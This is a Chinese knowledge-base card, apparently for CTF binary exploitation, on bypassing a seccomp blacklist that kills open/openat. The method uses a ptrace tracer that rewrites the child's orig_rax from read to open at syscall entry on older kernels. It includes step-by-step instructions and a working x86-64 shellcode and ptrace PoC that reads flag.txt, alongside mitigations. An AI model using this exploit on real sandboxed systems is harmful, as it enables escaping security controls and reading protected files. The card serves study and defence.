---
id: binary-pwn-sandbox-escape-seccomp-ptrace-orig-rax-syscall-rewrite
title: seccomp KILL 过滤禁 open/openat 的 ptrace 改号绕过：父进程在子进程 syscall-entry 停靠时 PTRACE_SETREGS 把 orig_rax 由 read(0) 改成 open(2)，借 seccomp 先判原号不再复查的顺序执行被禁 syscall
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: seccomp-kill-ptrace-orig-rax-syscall-rewrite-bypass
tags:
- pwn
- seccomp
- ptrace
- sandbox-escape
- syscall
- setregs
- orig-rax
- linux
- shellcode
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1408
  verified_at: '2026-12-20T06:11:02+08:00'
  notes: 已对照原文与图片核对：seccomp-tools dump 过滤规则（arch!=x86_64 KILL、sys_number>=0x40000000 KILL、open/openat KILL、其余 ALLOW）、ptrace(TRACEME)/tkill(SIGSTOP)/waitpid/PTRACE_SYSCALL/GETREGS/SETREGS 改 regs+0x78(orig_rax)=2/DETACH==0x11 与原文 payload 完全一致；未在本地复现，内核 4.8+ 顺序反转的边界为公开 commit 事实，需实测。
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-seccomp-ptrace-orig-rax-syscall-rewrite/
draft: false
kb_aliases:
- ptrace 修改 syscall 绕过 seccomp
- orig_rax 改 open
- PTRACE_SETREGS 改 syscall 号
- seccomp KILL 绕过
- 父进程 tracer 改号
- seccomp-tools open openat KILL
- PTRACE_TRACEME + SIGSTOP 自追踪
---

## 一句话结论

当 seccomp 过滤器只按系统调用号黑名单返回 KILL（如只杀 `open`、`openat` 与非法 arch/x32 号段，其余 ALLOW）且没禁 ptrace 时，可在 shellcode 里 fork 子进程：子进程 `ptrace(PTRACE_TRACEME)` 后 `tkill(gettid(), SIGSTOP)` 自停，父进程 `waitpid` 接住后 `PTRACE_SYSCALL` 恢复，在子进程下一次 syscall-entry 停靠时 `PTRACE_GETREGS/SETREGS` 把 `regs.orig_rax`（偏移 `0x78`）从 `read(0)` 改成 `open(2)` 再 `PTRACE_DETACH`——seccomp 已按原调用号放行过后不再复查，子进程的 `syscall` 实际以 `open("flag.txt")` 执行，拿到 fd 后 `read`/`write` 直接输出 flag。

## 原理

- **过滤器长什么样**：`seccomp-tools dump` 反汇编该题 BPF：`if (arch != ARCH_X86_64) return KILL`；`if (sys_number >= 0x40000000) return KILL`（杀 x32 号段）；`if (sys_number == open) return KILL`；`if (sys_number == openat) return KILL`；其余 `return ALLOW`。它放行了 `ptrace(101)`、`wait4(61)`、`tkill(200)`、`read(0)`、`write(1)`——这是整个绕过的前提。
- **seccomp 判定与 ptrace 停靠的先后**：x86 的系统调用入口是 `syscall_trace_enter` 两阶段——早期实现 phase1 先跑 `secure_computing`（seccomp），phase2 才做 ptrace syscall-entry 停靠（`ptrace_report_syscall_entry`）。于是 tracee 的入口停靠发生时，seccomp 已经用“原始”调用号（这里是 `read=0`，白名单）判过；tracer 此刻改 `orig_ax/orig_rax` 不会被重新检查。
- **改号为何能生效**：入口停靠由 tracer 恢复后，内核按 `regs->orig_ax` 派发真正的 syscall；只改号不改参数，原来 `read` 调用的寄存器现场恰好被布置成 open 的参数——`rax=0`→改 `orig_rax=2`，`rdi=rsp` 指向 `"flag.txt"`（open 的 path），`rsi=0`（O_RDONLY）、`rdx=0`（mode）都是 0。open 返回 fd 到 `rax`。
- **ptrace 握手细节**：`PTRACE_TRACEME` 后子进程不会立刻停；用 `tkill(tid, SIGSTOP)` 触发 group-stop，父进程第一次 `waitpid` 收到该停靠。父 `PTRACE_SYSCALL` 恢复后，子进程的下一次 `syscall`（被布置的 read）在入口停靠，父进程第二次 `waitpid` 即等到它。随后 `PTRACE_GETREGS(0xc)` → 写 `regs[0x78]=2`（`user_regs_struct.orig_rax` 偏移 0x78）→ `PTRACE_SETREGS(0xd)` → `PTRACE_DETACH(0x11)`。
- **子进程后续**：syscall 以 `open` 执行得 `rax=fd`；接着 `read(fd, rsp, 0x100)`（rax=0、rdi=rax、rsi=rsp、rdx=0x100）读文件内容到栈；再 `write(1, rsp, rax)` 输出。
- **版本边界（重要）**：该手法依赖上述“seccomp 先判定、ptrace 停靠在后”的顺序。Linux 4.8 起 x86 入口改为先 ptrace 停靠、后 seccomp（commit 93e35efb8de4，让 seccomp 看到 tracer 的改号），改号会被 seccomp 重新检查而 KILL；原文目标 2018 年实测成功（通常即老内核/旧实现），新内核上须先验证，不可直接假定成立。

## 触发条件

- seccomp 过滤器按 syscall 号黑名单拦截 `open`/`openat`（返回 KILL 或等价拒绝），且**未**拦截 `ptrace`、`tkill`/`kill`、`wait4`/`waitid`、`read`/`write` 与 `fork`/`clone`；
- 已获得任意代码执行（可运行 shellcode；NX 下先 mprotect 等把页变可执行）；
- 目标内核在 ptrace syscall-entry 停靠之前完成 seccomp 判定（老内核；新内核需实测，4.8+ 该路径被“seccomp after ptrace”堵上）；
- 被改号 syscall 的寄存器参数恰能满足目标 syscall 的语义（本卡用 read 的 rdi 指向文件名、rsi/rdx=0 → open(path, O_RDONLY, 0)）。

## 利用步骤

1. 用 `seccomp-tools dump` 看过滤器：确认 arch/号段检查、被禁的具体号（open/openat）、以及 ptrace/wait/tkill/fork/read/write 是否放行。
2. shellcode 第一段：`mmap(PROT_RWX)` 一块可写可执行页，`read(0, page, 0x400)` 读入第二阶段代码，然后 `fork()`；子进程（rax==0）跳去执行第二阶段，父进程继续做 tracer。
3. 第二阶段（子进程）：`ptrace(PTRACE_TRACEME,0,0,0)` → `gettid()` → `tkill(tid, 19/SIGSTOP)` 自停；恢复后执行 `push "flag.txt"; rax=0, rdi=rsp, rsi=0, rdx=0; syscall`（这次 read 会在入口被父进程停住）。
4. 父进程：`waitpid(child)` 接住 SIGSTOP 停靠 → `ptrace(PTRACE_SYSCALL=24, child)` → 再 `waitpid(child)` 等 syscall-entry 停靠 → `ptrace(PTRACE_GETREGS=12, child, &regs)` → `regs.orig_rax = 2`（regs+0x78）→ `ptrace(PTRACE_SETREGS=13, child, &regs)` → `ptrace(PTRACE_DETACH=17, child)`。
5. 子进程的 syscall 以 `open("flag.txt", O_RDONLY, 0)` 执行，`rax=fd`；随后 `read(fd, rsp, 0x100)`、`write(1, rsp, rax)` 打印文件内容。

## PoC

pwntools 结构（关键步骤；父进程侧）：

```python
# parent (rax == child pid after fork)
waitpid(child, 0, 0)                          # 接住 SIGSTOP group-stop
ptrace(PTRACE_SYSCALL, child, 0, 0)           # 24; 恢复子进程
waitpid(child, 0, 0)                          # 等子进程下一次 syscall-entry 停靠
ptrace(PTRACE_GETREGS, child, 0, &regs)       # 12
regs.orig_rax = 2                             # regs+0x78: open
ptrace(PTRACE_SETREGS, child, 0, &regs)       # 13
ptrace(PTRACE_DETACH, child, 0, 0)            # 17; 放开子进程
```

子进程侧（第二阶段代码被放到 mmap 的 RWX 页里执行）：

```asm
; ptrace(PTRACE_TRACEME, 0, 0, 0)
mov rax, 101; xor rdi, rdi; xor rsi, rsi; xor rdx, rdx; call rax
; gettid -> rdi ; tkill(tid, SIGSTOP)
mov rax, 186; syscall
mov rdi, rax
mov rsi, 19
mov rax, 200
syscall
; push "flag.txt" on stack (rdi = rsp)
; read(0, rsp, 0) —— syscall 入口被父进程停住并把 orig_rax 改成 2 -> open("flag.txt",0,0)
xor eax, eax
mov rdi, rsp
xor esi, esi
xor edx, edx
syscall                    ; === 实际执行 open("flag.txt", O_RDONLY, 0) ===
; read(fd=rax, rsp, 0x100) ; write(1, rsp, rax)
mov rdi, rax
xor eax, eax
mov rsi, rsp
mov edx, 0x100
syscall
mov rdx, rax
mov edi, 1
mov rsi, rsp
mov eax, 1
syscall
```

## 变体与关联

- 与既有 `binary-pwn-sandbox-escape-seccomp-ret-trace-ptrace-tracer-allow` 的区别：那条针对返回 `SECCOMP_RET_TRACE` 的过滤器（自建 tracer 用 `PTRACE_O_TRACESECCOMP` 放行）；本卡针对返回 KILL 的纯号黑名单，靠“seccomp 先判原号、ptrace 后停靠”的顺序在停靠后改 `orig_rax`，不依赖 TRACE 语义。
- 同目录其它 seccomp 绕法：io_uring 提交 SQE 完成 `openat`（不经 syscall 号判定，`binary-pwn-sandbox-escape-seccomp-io-uring-sqe-openat-read-write`）、`SECCOMP_RET_TRACE` 放行、exit-only 过滤下的 symtab 泄露 oracle 等，触发过滤器形态各不相同。
- 原文实测失败的旁路：`name_to_handle_at + open_by_handle_at`（本地 Kali 可、服务器失败，需 CAP_DAC_READ_SEARCH/root）；`retf` 切 32 位模式后发 32 位 syscall（seccomp 的 arch != x86_64 检查直接 KILL）；上传 32 位程序再 `execve`（同样撞 arch/号段或打不开文件）。
- 通用前提：只要过滤器按号黑名单且放行 ptrace，任何“tracer 在停靠点改 syscall 号/参数”的路径都可能把允许调用变成被禁调用。

## 检测与防御

- 过滤器要同时封住 ptrace/kill/tkill/wait/process_vm_* 等“可改执行流”的系统调用，并对参数（fd、路径、flags）做白名单判定，而非只按 syscall 号黑名单；
- 敏感文件不要仅靠 seccomp 防护：用权限/挂载命名空间/chroot 隔离使 open 成功也读不到（沙箱进程非 root、flag 所在路径不可达）；
- 关注内核版本：4.8+ 已把 seccomp 判定移到 ptrace 入口停靠之后，tracer 改号会被复查；升级内核并确认该顺序生效；
- 审计可检查 `seccomp-tools dump` 是否放行 ptrace/tkill/wait4 与 `arch`/x32 段检查是否完整。
